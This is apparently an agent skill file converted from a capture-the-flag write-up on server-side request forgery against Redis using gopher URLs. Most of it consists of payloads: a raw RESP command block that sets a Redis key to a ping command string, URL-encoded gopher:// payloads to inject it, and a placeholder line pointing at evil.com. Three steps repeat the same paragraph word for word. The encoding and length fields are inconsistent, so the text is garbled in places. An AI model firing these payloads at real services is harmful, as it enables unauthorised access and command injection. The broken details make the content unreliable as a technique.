---
id: challenge-redis-ssrf-abca10
name: redis ssrf
description: If the target server runs Redis server and the website interacts with the Redis server, we can modify the key value in the Redis and reflects the result through SSRF using gopher.
category: pwn
triggers: [redis ssrf, general, unknown, redis, ssrf]
tools: []
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-3265a5babe26
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# redis ssrf

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-3265a5babe26.json` (`TECH-085355F1A2C260C0`)
**Source validation:** `imported`

## When to use

- redis ssrf
- general
- Unknown

## Steps

### 1. Investigation

If the target server runs Redis server and the website interacts with the Redis server, we can modify the key value in the Redis and reflects the result through SSRF using gopher.

```bash
url=http://evil.com/
```

### 2. Payload Manually

To make the payload for SSRF manually, we need to know what commands to insert. To make it clear, try to demonstrate the command (RESP format) to update the target key value in Redis. Please see the Redis commands for details. Below is the example command same as SET user .... Then we need to format the above command for the gopher URL. It’s need to be URL encoded conained %0D%0A (\r\n). Finally we get the payload. Copy it and paste to where the payload affects the result.

```bash
telnet {target_ip} 6379
*3 # 3 arguments ("SET", "user", "")
$3 # 3 length of the string "SET"
SET
$4 # 4 length of the string "user" key
user
$18 # 18 length of the string ""
ping+-c+1+{target_ip}
```

### 3. Payload Manually (command 2)

To make the payload for SSRF manually, we need to know what commands to insert. To make it clear, try to demonstrate the command (RESP format) to update the target key value in Redis. Please see the Redis commands for details. Below is the example command same as SET user .... Then we need to format the above command for the gopher URL. It’s need to be URL encoded conained %0D%0A (\r\n). Finally we get the payload. Copy it and paste to where the payload affects the result.

```bash
gopher://{target_ip}:6379/_%0D
%0D%0A # \r\n
%2A3 # *3
%0D%0A # \r\n
%243 # $3
%0D%0A # \r\n
SET
%0D%0A # \r\n
%244 # $4
%0D%0A # \r\n
user
%0D%0A # \r\n
%2418 # $18
%0D%0A
ping%2B%2Dc%2B1%2B10%2E0%2E0%2E2 # ping+-c+1+{target_ip}
%0D%0A
```

### 4. Payload Manually (command 3)

To make the payload for SSRF manually, we need to know what commands to insert. To make it clear, try to demonstrate the command (RESP format) to update the target key value in Redis. Please see the Redis commands for details. Below is the example command same as SET user .... Then we need to format the above command for the gopher URL. It’s need to be URL encoded conained %0D%0A (\r\n). Finally we get the payload. Copy it and paste to where the payload affects the result.

```bash
gopher://{target_ip}:6379/_%250D%0A%250D%250A%0A%252A3%0A%250D%250A%0A%25243%0A%250D%250A%0ASET%0A%250D%250A%0A%25244%0A%250D%250A%0Auser%0A%250D%250A%0A%252418%0A%250D%250A%0Aping+-c+1+{target_ip}%0A%250D%250A
```

## Placeholders to review

`SET`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
